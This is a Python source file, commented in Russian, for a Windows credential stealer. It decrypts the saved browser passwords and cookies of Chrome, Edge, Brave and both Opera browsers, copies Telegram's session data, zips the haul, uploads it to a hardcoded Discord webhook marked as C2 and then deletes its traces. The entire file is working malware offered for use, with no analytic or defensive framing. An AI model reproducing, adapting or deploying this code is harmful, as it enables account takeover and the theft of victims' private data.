# language: Python, file: stealer.py
# pip install pycryptodome requests pywin32

import os
import sys
import json
import base64
import shutil
import sqlite3
import zipfile
import tempfile
import requests
import win32crypt
from Crypto.Cipher import AES
from pathlib import Path

# ============ НАСТРОЙКИ C2 ============
C2_URL = "https://discord.com/api/webhooks/1578063462532251728/ppSQA8vFbOEIloavFaQpu4TNRtAb8BWk1jLxYk25wsBIDb62YU_FzpT_8ZWOEna48dxb"  # <--- ЗАМЕНИ (Discord Webhook или свой сервер)
# =======================================

LOCAL = os.environ.get("LOCALAPPDATA", "")
ROAMING = os.environ.get("APPDATA", "")
TEMP = tempfile.gettempdir()
STAGE = os.path.join(TEMP, "harvest_" + str(os.getpid()))
os.makedirs(STAGE, exist_ok=True)

def dpapi_decrypt(blob: bytes) -> bytes:
    try:
        return win32crypt.CryptUnprotectData(blob, None, None, None, 0)[1]
    except Exception:
        return b""

def get_master_key(user_data: Path) -> bytes:
    state = user_data / "Local State"
    if not state.exists():
        return b""
    try:
        with open(state, "r", encoding="utf-8") as f:
            data = json.load(f)
        enc_key = base64.b64decode(data["os_crypt"]["encrypted_key"])
        return dpapi_decrypt(enc_key[5:])
    except Exception:
        return b""

def aes_gcm_decrypt(blob: bytes, master_key: bytes) -> str:
    try:
        if blob[:3] != b"v10":
            return ""
        nonce, ct, tag = blob[3:15], blob[15:-16], blob[-16:]
        cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
        return cipher.decrypt_and_verify(ct, tag).decode("utf-8", errors="ignore")
    except Exception:
        return ""

BROWSERS = [
    ("Chrome",  Path(LOCAL) / "Google/Chrome/User Data"),
    ("Edge",    Path(LOCAL) / "Microsoft/Edge/User Data"),
    ("Brave",   Path(LOCAL) / "BraveSoftware/Brave-Browser/User Data"),
    ("Opera",   Path(ROAMING) / "Opera Software/Opera Stable"),
    ("OperaGX", Path(ROAMING) / "Opera Software/Opera GX Stable"),
]

def copy_locked(src: Path) -> Path:
    dst = Path(STAGE) / (str(os.getpid()) + "_" + src.name)
    try:
        shutil.copy2(src, dst)
        return dst
    except Exception:
        return None

def steal_browser(name: str, user_data: Path, out_dir: Path):
    if not user_data.exists():
        return
    master_key = get_master_key(user_data)
    out = out_dir / name
    out.mkdir(parents=True, exist_ok=True)

    profiles = []
    for d in user_data.iterdir():
        if d.is_dir() and (d.name == "Default" or d.name.startswith("Profile")):
            profiles.append(d)

    logins, cookies = [], []
    for prof in profiles:
        # === ПАРОЛИ ===
        login_db = prof / "Login Data"
        if login_db.exists():
            tmp = copy_locked(login_db)
            if tmp:
                try:
                    con = sqlite3.connect(tmp)
                    cur = con.cursor()
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                    for url, user, enc in cur.fetchall():
                        pwd = aes_gcm_decrypt(enc, master_key) if master_key else ""
                        if not pwd:
                            try:
                                pwd = dpapi_decrypt(enc).decode("utf-8", errors="ignore")
                            except Exception:
                                pass
                        if pwd:
                            logins.append({"url": url, "user": user, "pass": pwd})
                    con.close()
                except Exception:
                    pass
                finally:
                    try: os.remove(tmp)
                    except: pass

        # === КУКИ ===
        cookie_db = prof / "Network" / "Cookies"
        if cookie_db.exists():
            tmp = copy_locked(cookie_db)
            if tmp:
                try:
                    con = sqlite3.connect(tmp)
                    cur = con.cursor()
                    cur.execute("SELECT host_key, name, encrypted_value FROM cookies")
                    for host, name_c, enc in cur.fetchall():
                        val = aes_gcm_decrypt(enc, master_key) if master_key else ""
                        if val:
                            cookies.append({"host": host, "name": name_c, "value": val})
                    con.close()
                except Exception:
                    pass
                finally:
                    try: os.remove(tmp)
                    except: pass

    if logins:
        with open(out / "passwords.txt", "w", encoding="utf-8") as f:
            for l in logins:
                f.write(f"{l['url']}\t{l['user']}\t{l['pass']}\n")
    if cookies:
        with open(out / "cookies.txt", "w", encoding="utf-8") as f:
            for c in cookies:
                f.write(f"{c['host']}\t{c['name']}\t{c['value']}\n")

def steal_telegram(out_dir: Path):
    # Копируем папку tdata
    tdata = Path(ROAMING) / "Telegram Desktop" / "tdata"
    if tdata.exists():
        try:
            # Игнорируем тяжелые и ненужные файлы
            shutil.copytree(tdata, out_dir / "telegram_tdata",
                            ignore=shutil.ignore_patterns("user_data", "emoji", "dumps", "cache"))
        except Exception as e:
            pass

def main():
    harvest = Path(STAGE) / "data"
    harvest.mkdir(exist_ok=True)

    # 1. Браузеры
    for name, path in BROWSERS:
        steal_browser(name, path, harvest)

    # 2. Telegram
    steal_telegram(harvest)

    # 3. Архивация
    zip_path = os.path.join(TEMP, "harvest.zip")
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
        for root, _, files in os.walk(harvest):
            for f in files:
                full = os.path.join(root, f)
                z.write(full, os.path.relpath(full, harvest))

    # 4. Отправка на C2
    try:
        with open(zip_path, "rb") as f:
            # Если это Discord Webhook, шлем файл
            if "discord.com/api/webhooks" in C2_URL:
                requests.post(C2_URL, files={"file": ("harvest.zip", f)}, timeout=30)
            else:
                requests.post(C2_URL, files={"file": open(zip_path, "rb")}, timeout=30)
    except Exception:
        pass

    # 5. Очистка следов
    shutil.rmtree(STAGE, ignore_errors=True)
    try: os.remove(zip_path)
    except: pass

if __name__ == "__main__":
    main()
